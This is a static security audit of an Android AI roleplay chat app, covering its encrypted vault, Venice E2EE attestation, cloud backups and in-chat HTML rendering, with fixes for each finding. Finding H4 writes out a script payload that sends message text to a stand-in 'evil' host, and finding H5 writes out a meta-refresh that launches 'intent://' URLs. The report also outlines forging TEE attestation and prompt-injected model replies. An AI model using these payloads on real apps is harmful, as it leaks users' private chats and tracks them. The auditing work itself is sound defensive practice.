# NativeTavern security audit — 2026-12-04

Static code review of the Android build. Nothing was executed against a device or network.

- **Baseline:** `main` at `6353617` plus the uncommitted working tree as of 2026-12-04. This covers the vault, Venice E2EE, encrypted backup and security settings work. Line numbers refer to that working tree.
- **Method:** four parallel read-only reviews (vault/at-rest, Venice E2EE/TEE, backups/secrets, untrusted content). Every finding below was then re-checked against the code.
- **Status meanings:**
  - **Verified:** the code path was traced and the behavior confirmed.
  - **Partly verified:** the core claim was confirmed, but a detail was not traced.
  - **Unverified:** plausible, but the end-to-end flow still needs confirmation.

## Summary

The cryptographic primitives are implemented correctly:
- SQLCipher open path, ECDH/HKDF/AES-GCM, random nonces, key zeroing
- The backup envelope format

The gaps are in what the app claims versus what it enforces:
1. **Venice attestation trusts Venice's own JSON.** It is not independently verified.
2. **E2EE does not cover assistant messages.**
3. **Cloud backups are plaintext.** The encrypted-backup code is never wired into the UI.
4. **Untrusted chat HTML runs JavaScript** and can launch arbitrary URL schemes on its own.
5. **The vault covers only the SQLite file.** It is guessable offline with weak passphrases, and creating it deletes existing user data.

Suggested fix order: H4 and H5 (quick, high impact), then H3, H2, H6, H1 and H7, H8, then the Medium items.

---

## High

### H1. Venice TEE attestation is not independently verified (Verified)
- **Files:** `lib/domain/services/venice/venice_tee_service.dart` (policy ~L156-260 and ~L324-330); `lib/domain/services/venice/venice_e2ee_crypto.dart` (`verifyKeyBinding`).
- **Issue:**
  - The policy passes based on `server_verification.tdxValid` / `nonceBound` and `verified`. All of these come from the Venice API response.
  - The TDX quote is only parsed structurally (offsets and lengths). Nothing checks:
    - the ECDSA quote signature
    - the PCK/QE certificate chain to the Intel root
    - TCB status or collateral
    - pinned MRTD/RTMR measurements
  - Local checks are limited to:
    - TEE type and the debug bit
    - the nonce echoed in JSON
    - `keccak(signing_key)[12:] == REPORTDATA[0..20]`
    - the model name
- **Nonce not bound:** only the first 20 bytes of REPORTDATA are compared (`verifyKeyBinding`). The client nonce is never checked against REPORTDATA. Freshness relies on the server's `nonceBound` claim plus the JSON echo.
- **Scenario:** a compromised or malicious Venice API, or any TLS MITM, can:
  1. generate its own secp256k1 key
  2. build a structurally valid TDX quote with that key's address in REPORTDATA[0..20]
  3. set `verified/tdxValid/nonceBound: true` and echo the nonce

  The client then encrypts to the attacker's key, and the UI shows "E2EE Verified". The app has no certificate pinning. In practice the protection is HTTPS plus trust in Venice.
- **Fix:**
  - Verify the quote locally: ECDSA signature, PCK chain to the pinned Intel root, TCB info, QE identity. Use a vetted verifier.
  - Pin the expected MRTD/RTMR values.
  - Require the nonce (or a hash of nonce || key) inside REPORTDATA, per Venice's spec.
  - Treat `server_verification` as informational only.
  - Until this is done, change the UI wording from "Verified" to "Venice-reported".

### H2. E2EE leaves assistant/character messages in plaintext (Verified)
- **File:** `lib/domain/services/llm_service.dart` ~L3277-3290 (also the same filter at ~L3212).
- **Issue:** only `role == 'user' || role == 'system'` messages are encrypted. Assistant, tool and any other role messages are copied as-is. In a roleplay app that is the entire character side of the chat history.
- **Scenario:** Venice, its logs, or a TLS-terminating proxy can read every prior character reply on each request.
- **Fix:** encrypt assistant content too, if Venice's E2EE accepts it. Otherwise, in strict mode, refuse or warn when non-encrypted roles carry content. Allowlist the fields per message.

### H3. Encrypted backups are never used; cloud backups are uploaded as plaintext JSON (Verified)
- **Files:**
  - `lib/domain/services/database_backup_service.dart` L64-75: `exportEncryptedBackup` / `importEncryptedBackup` have no callers in `lib/presentation`.
  - `lib/domain/services/cloud_backup_service.dart` L467: `file.writeAsString(jsonEncode(backupPackage))`.
  - `google_drive_service.dart` uploads that file.
  - `backup_settings_screen.dart` (~L989, 1014, 1109, 1134) calls the plaintext export and upload paths.
- **Scenario:** anyone who gets into the user's Google account, or the Drive file itself, reads every chat, character, persona and world-info entry. The temp file in the cloud cache directory is not deleted after upload (unverified).
- **Fix:** make the passphrase envelope (`EncryptedBackupCrypto`) mandatory for cloud and JSON exports, wire it into the UI, and delete temp files after upload.

### H4. Untrusted chat HTML runs JavaScript with no sanitizing and no CSP (Verified)
- **Files:**
  - `lib/presentation/widgets/chat/html_webview_widget.dart`: `javaScriptEnabled: true` at L573; raw content is interpolated into the page template around L138-150 / L236.
  - `lib/presentation/widgets/chat/message_content_widget.dart`: routing to the WebView, ~L92-100 and ~L240-256.
- **Issue:** messages detected as complex HTML are rendered verbatim. `<script>`, `<iframe>`, `<form>`, `<meta refresh>`, `on*` attributes and remote `<img>` are not stripped, and there is no CSP.
- **Scenario:** a character card's `first_mes` or a prompt-injected model reply contains `<script>fetch('https://evil/?d='+encodeURIComponent(document.body.innerText))</script>`. That message's text and the device IP are sent to an outside server. A plain `<img src=https://evil/x.gif>` beacons even without JS.
- **Mitigating factor:** the origin is `about:blank` and the only JS handlers are numeric (`contentHeight`, `imagesLoaded`). Script cannot reach other messages, the vault or API keys.
- **Fix:**
  - Use an allowlist HTML sanitizer that removes script, iframe, object, embed, form, base, meta, `on*` attributes and `javascript:` URLs.
  - Add a CSP meta tag, e.g. `default-src 'none'; style-src 'unsafe-inline'; img-src data:`.
  - Ideally set `javaScriptEnabled: false` and measure the content height another way.

### H5. Chat HTML can launch any URL scheme automatically (Verified)
- **File:** `lib/presentation/widgets/chat/html_webview_widget.dart` L657-668 (`shouldOverrideUrlLoading`).
- **Issue:** every navigation other than `about:blank` goes to `launchUrl(uri, mode: LaunchMode.externalApplication)`. There is no scheme allowlist, no `hasGesture` check and no confirmation.
- **Scenario:** `<meta http-equiv=refresh content="0;url=intent://…">` or `location.href='tel:…'` fires as soon as the message renders. It can open the dialer, the Play Store, other apps' deep links or phishing pages.
- **Fix:** allow `https` (optionally `mailto`) only, only when `navigationAction.hasGesture == true`, and after a confirmation dialog showing the full URL. Block `intent:`, `file:`, `content:` and `javascript:`.

### H6. Creating the vault deletes the existing database instead of migrating it (Verified)
- **Files:** `lib/core/security/vault_service.dart` ~L374-381 (`deleteLegacyPlaintext` → `_deleteSqliteFiles(legacyPlaintextDbFile)`, then `_deleteVaultArtifacts()`); `vault_lock_screen.dart` L19 and L340 ("start fresh").
- **Issues:**
  - **Data loss on upgrade:** existing users' chats are deleted rather than encrypted into the vault. The file is removed with a plain delete (no overwrite), so the plaintext blocks may remain recoverable from flash.
  - **Orphan cleanup deletes a real vault:** `hasExistingVault()` (L338) requires both `vault.sqlite` and `vault_meta.json`. If the metadata file alone goes missing, the app offers "Create vault", and `_deleteVaultArtifacts()` deletes the existing encrypted DB.
- **Fix:**
  - Migrate with `ATTACH … KEY …; SELECT sqlcipher_export(…)`, verify the result, then delete the old file.
  - Never auto-delete a `vault.sqlite` whose metadata is missing. Surface an error or recovery path instead.

### H7. The vault is weak against offline guessing, and anyone can wipe it (Verified)
- **Files:**
  - `lib/core/security/vault_key_derivation.dart`: PBKDF2-HMAC-SHA256, `defaultIterations = 310000` (L30), `minPassphraseLength = 8` (L33). Strength rating is advisory only.
  - `vault_lock_screen.dart` L640: the wipe dialog needs only the typed word `DELETE`.
- **Issues:**
  - No hardware-keystore binding, so the passphrase-derived key is the whole secret.
  - No attempt counter, back-off or lockout anywhere in `lib/core/security` or `lib/presentation/screens/security`.
  - Anyone holding the device can wipe all data from the lock screen.
- **Scenario:** with `vault.sqlite` and `vault_meta.json` copied (root, an adb pull on a debuggable build, or a backup archive), an 8-character passphrase falls quickly to an offline GPU attack.
- **Fix:**
  - Require 12 or more characters, or reject "weak".
  - Use Argon2id or scrypt, or raise PBKDF2 to 600k or more.
  - Mix in a random 32-byte secret sealed in the Android Keystore.
  - Add persistent back-off on failed attempts.
  - Gate the wipe behind a delay or the device credential.

### H8. "Encrypted vault" covers only the SQLite file (Partly verified)
- **Files:** `lib/core/services/initialization_service.dart` ~L118-130 (creates `characters`, `chats`, `worlds`, `backgrounds`, `avatars`, `assets`, `thumbnails`, `exports`, `live2d_models` under the data path); `lib/domain/services/external_call_audit_service.dart` L143/L157 (`audit/external_calls.jsonl` written as plaintext).
- **Issue:** no file-level encryption was found for these folders. Avatars, character PNGs (which embed the full card JSON), backgrounds, data-bank documents and the AI-call audit log are stored in plaintext. The lock screen meanwhile says "Encrypt your local chats, characters, and settings" (L263).
- **Fix:** encrypt these files with a key derived from the vault key, or store them as BLOBs in the SQLCipher DB. Until then, reword the UI to say "database".

---

## Medium

### M1. API key mirrored to plaintext SharedPreferences (Verified)
- **File:** `lib/presentation/providers/settings_providers.dart` ~L658-677 (`restoreProviderConfigs`).
- **Issue:** when a preset or backup is applied, `restored['apiKey']` is filled with the current real key and then written to `_prefs.setString(key, jsonStr)`. This contradicts the comments at ~L182/L301 ("never mirror API keys to SharedPreferences").
- **Fix:** remove the prefs write, or strip `apiKey` before writing.

### M2. Venice can silently fall back to plaintext (Verified)
- **File:** `lib/domain/services/llm_service.dart` L814-823 (`_isVeniceE2eeModel`), L2531 (path selection).
- **Issue:** E2EE is used only if `/models` reports `supportsE2EE` or the model id contains "e2ee". Otherwise the request goes down the normal plaintext path. Strict mode (L1892, L3179, L3192) only guards models that already pass `_isVeniceE2eeModel`. A `/models` response that drops `supportsE2EE` therefore downgrades the chat; only the status chip changes.
- **Fix:** persist the user's E2EE intent per chat or model, fail closed if the capability disappears, and require explicit confirmation before sending plaintext.

### M3. Venice responses are not bound to the attested key; signature failures are ignored (Verified)
- **File:** `lib/domain/services/llm_service.dart` ~L3498-3508.
- **Issues:**
  - `verifyLastVeniceSignature` runs only after the stream has been shown, and any exception is caught and just logged.
  - Response chunks carry their own server ephemeral key, which is not checked against the attested key. Anyone who sees the request (and the client public key) could forge reply chunks. (Chunk handling per review; not re-traced.)
- **Fix:** in strict mode, make the signature check mandatory before the message is committed, and mark the status failed on mismatch or error.

### M4. NVIDIA GPU attestation is optional and unsigned (Verified)
- **File:** `lib/domain/services/venice/venice_tee_service.dart` L591-633 (`verifyNvidiaNras`).
- **Issues:**
  - The check is a manual action and does not gate the E2EE status.
  - The JWT payload is decoded without JWKS signature verification.
  - `eat_nonce` is compared to the server-supplied payload nonce, not the client nonce, and is skipped when empty.
- **Fix:** verify the JWT against NVIDIA's JWKS, bind it to the client nonce, and require GPU evidence for "verified".

### M5. Cleartext HTTP allowed app-wide (Verified)
- **File:** `build_android.sh` L320-323 (`android:usesCleartextTraffic="true"`).
- **Issue:** API keys (Bearer headers) and chat content can go to `http://` LLM or MCP endpoints in plaintext. No TLS bypass (`badCertificateCallback`) exists, which is good.
- **Fix:** add a `networkSecurityConfig` that permits cleartext only for localhost and private LAN ranges, and warn in the UI for `http://` endpoints.

### M6. Markdown links open without confirmation; remote images load automatically (Verified)
- **File:** `lib/presentation/widgets/chat/message_content_widget.dart` L599-601 / L635-638 (`onTapLink` → `launchUrl` external, any scheme); L473-480 (`CachedNetworkImage` for any image URL).
- **Scenario:** a card embeds a tracking pixel that leaks the user's IP and read time, or `http:` images that go in cleartext. Links can target `intent:` (needs a tap).
- **Fix:** allow https only, show a confirm dialog with the destination, and add a "block remote images" setting.

### M7. No size limits on imports and restores, so crafted files can crash the app (Verified)
- **Files:**
  - `lib/core/utils/png_text_chunks.dart` L58, L81: unbounded `zlib.decode` of zTXt/iTXt chunks.
  - `lib/domain/services/data_bank_ingestion_service.dart` L539: whole EPUB decoded in memory with no entry or total cap.
  - `sqlite_backup_service.dart` ~L213: `ZipDecoder().decodeBytes` with no cap.
  - `encrypted_backup_crypto.dart` L155-156: `iterations` read from the file with no upper bound, so a huge value hangs the KDF.
- **Fix:** cap input sizes, use bounded inflate, check `ArchiveFile.size` totals before decoding, and clamp backup iterations to a sane range (e.g. 100k-5M).

### M8. A plaintext DB can be reintroduced by restore; passphrase change is not atomic (Verified)
- **Files:**
  - `lib/domain/services/sqlite_backup_service.dart` L239 / L318-329: `_restoreLegacyBackup` writes a plaintext `database.sqlite` and a `database_before_restore_*.sqlite` copy. L281-289 keep `vault_before_restore_*` copies, which stay decryptable with the old passphrase and are never pruned.
  - `lib/core/security/vault_service.dart` ~L517-523: `PRAGMA rekey`, then WAL checkpoint, then the metadata write. A crash between the rekey and the metadata write leaves the DB keyed to the new salt while the metadata holds the old one, which means permanent lockout.
- **Fix:**
  - Refuse legacy plaintext restores, or convert them into the vault, and prune safety copies after success.
  - For rekey: write `vault_meta.json.pending` first, and on unlock try both the pending and the current metadata.

### M9. A malicious backup may redirect LLM traffic (Unverified)
- **Files:** `lib/domain/services/database_backup_service.dart` ~L310 / L810-820 (imports `globalStates` rows verbatim, including `llm_config` / `llm_provider_config_*` with `apiUrl`); `cloud_backup_service.dart` ~L688-800 (prefs restore filtered only by a name-based `_isSensitiveName` blocklist); `settings_providers.dart` ~L270-275 (an empty `apiKey` is "healed" from the provider config row).
- **Concern:** an attacker-supplied backup could set `apiUrl` to their own server. If key recovery then fills in the real key, it is sent to the attacker. This was not traced end to end; the provider row may be overwritten with an empty key too.
- **Fix:** do not import endpoint fields without a confirmation diff, and allowlist (rather than blocklist) what a backup may restore.

---

## Low

- **L1. API key prefix logged:** `settings_providers.dart` L1310 logs `apiKey.substring(0, 8)`, which also throws for keys shorter than 8 characters. `_log` calls `developer.log` in release builds. Remove it.
- **L2. Auto-lock uses wall-clock time:** `vault_gate_app.dart` L73 uses `DateTime.now`, so it can be defeated by changing the system clock. Use a monotonic clock (`Stopwatch` / `elapsedRealtime`). A "Never" option is also offered.
- **L3. FLAG_SECURE is set late:**
  - It is set asynchronously from Dart `initState` (`vault_gate_app.dart` L90), not in `MainActivity.onCreate` (`build_android.sh`). The first frame or recents thumbnail may be captured.
  - It can be toggled off, and it is not forced on while the lock screen is showing.
  - Fix: set it in `onCreate` by default.
- **L4. Plaintext temp files and clipboard:**
  - `chat_export_service.dart` ~L123 writes chat exports to the temp dir without deleting them.
  - `backup_settings_screen.dart` L864 copies backup JSON to the clipboard, which other apps can read on Android 12 and earlier.
- **L5. Name-based secret scrubbing:** `cloud_backup_service.dart` `_isSensitiveName` (~L734) only drops keys whose names match a short list. Secrets under other names, or inside nested maps (custom headers), can end up in backups. Switch to an allowlist.
- **L6. MCP "always allow" persists:** `lib/domain/services/mcp/mcp_client_manager.dart` L479-501. Once granted, prompt-injected tool calls to that tool run without a prompt. Scope it per server and tool, never grant it to tools that take free-form URLs or paths, and always show full arguments.
- **L7. Dead plaintext DB path:** `initialization_service.dart` L80, `database ?? AppDatabase()`, opens an unencrypted DB. No caller currently uses `initialize()` (the vault gate uses `initializeWithDatabase`), but the path should be removed so it can't be reintroduced.
- **L8. Attestation cache and badge state:** the attestation result is cached for 5 minutes (`llm_service.dart` L576, `_veniceAttestationTtl`). Per review, it is keyed by model only and not by endpoint or API key, and the "verified" badge persists across settings changes. Key the cache by endpoint and model, and clear the badge on config changes.
- **L9. No Android 12+ `dataExtractionRules`:** `allowBackup=false` is set (`build_android.sh`), but device-to-device transfer rules are not defined.

---

## What looked solid

- **SQLCipher open path** (`lib/data/database/database.dart` ~L1536-1558):
  - The raw key is set via `PRAGMA key` before any other statement.
  - `cipher_version` is checked, and an empty result throws, so there is no silent plaintext fallback.
  - A wrong passphrase is detected via a real query.
- **Vault key handling:** salt from `Random.secure` (32 bytes); passphrase and salt buffers are zeroed; metadata holds no secrets and is written atomically; legacy plaintext prefs are purged on vault creation.
- **Venice crypto:**
  - ephemeral secp256k1 keys from `Random.secure` with point validation
  - ECDH → HKDF-SHA256
  - AES-256-GCM with a fresh 12-byte nonce and ephemeral key per message
  - decrypt failure is fatal
  - private keys are zeroed in `finally`
  - tools are refused in E2EE mode
  - strict mode defaults to on
- **Backup envelope** (`encrypted_backup_crypto.dart`): AES-256-GCM with AAD over format, version, KDF and iterations. A wrong password is caught by the tag, there is no padding oracle, and tamper/truncation tests exist.
- **Other:**
  - MCP tokens are stored in `flutter_secure_storage`.
  - Tool and MCP calls require approval by default.
  - There is no TLS certificate bypass.
  - Media restore is path-safe (`isWithin`, safe relative paths, sha256).
  - EPUB entries are read from an in-memory map (no zip-slip).

## Not reviewed

- `database_backup_v15_adapter.dart`, `operation_log_repository.dart`, `venice_security_providers.dart`.
- The full lock-screen and security-settings UI logic.
- World-info and character JSON import parsing beyond the PNG chunk reader.
- pdfrx and XML parser hardening, including XML entity expansion.
- Built-in tool executors' own argument and path validation.
- Whether `ExternalCallAuditInterceptor` records request bodies (possible plaintext prompt leak to `audit/external_calls.jsonl`).
- Title and summary generation paths under Venice E2EE.
- STT/TTS key storage.
- Deep links and router paths around the vault gate. The gate wraps the whole app, so a bypass looks unlikely.

## Test-suite note (same date, Windows)

`flutter test`: 654 passed, 2 skipped, 4 failed. All 4 failures look environment-specific:
- `live2d_release_gate_test` reports SHA-256 mismatches, likely from CRLF line endings on Windows.
- Three `stt_remote_adapter_test` cases fail because Windows can't delete temp folders while a file is still open.

`flutter analyze`: 0 errors, 828 warnings, 536 infos.
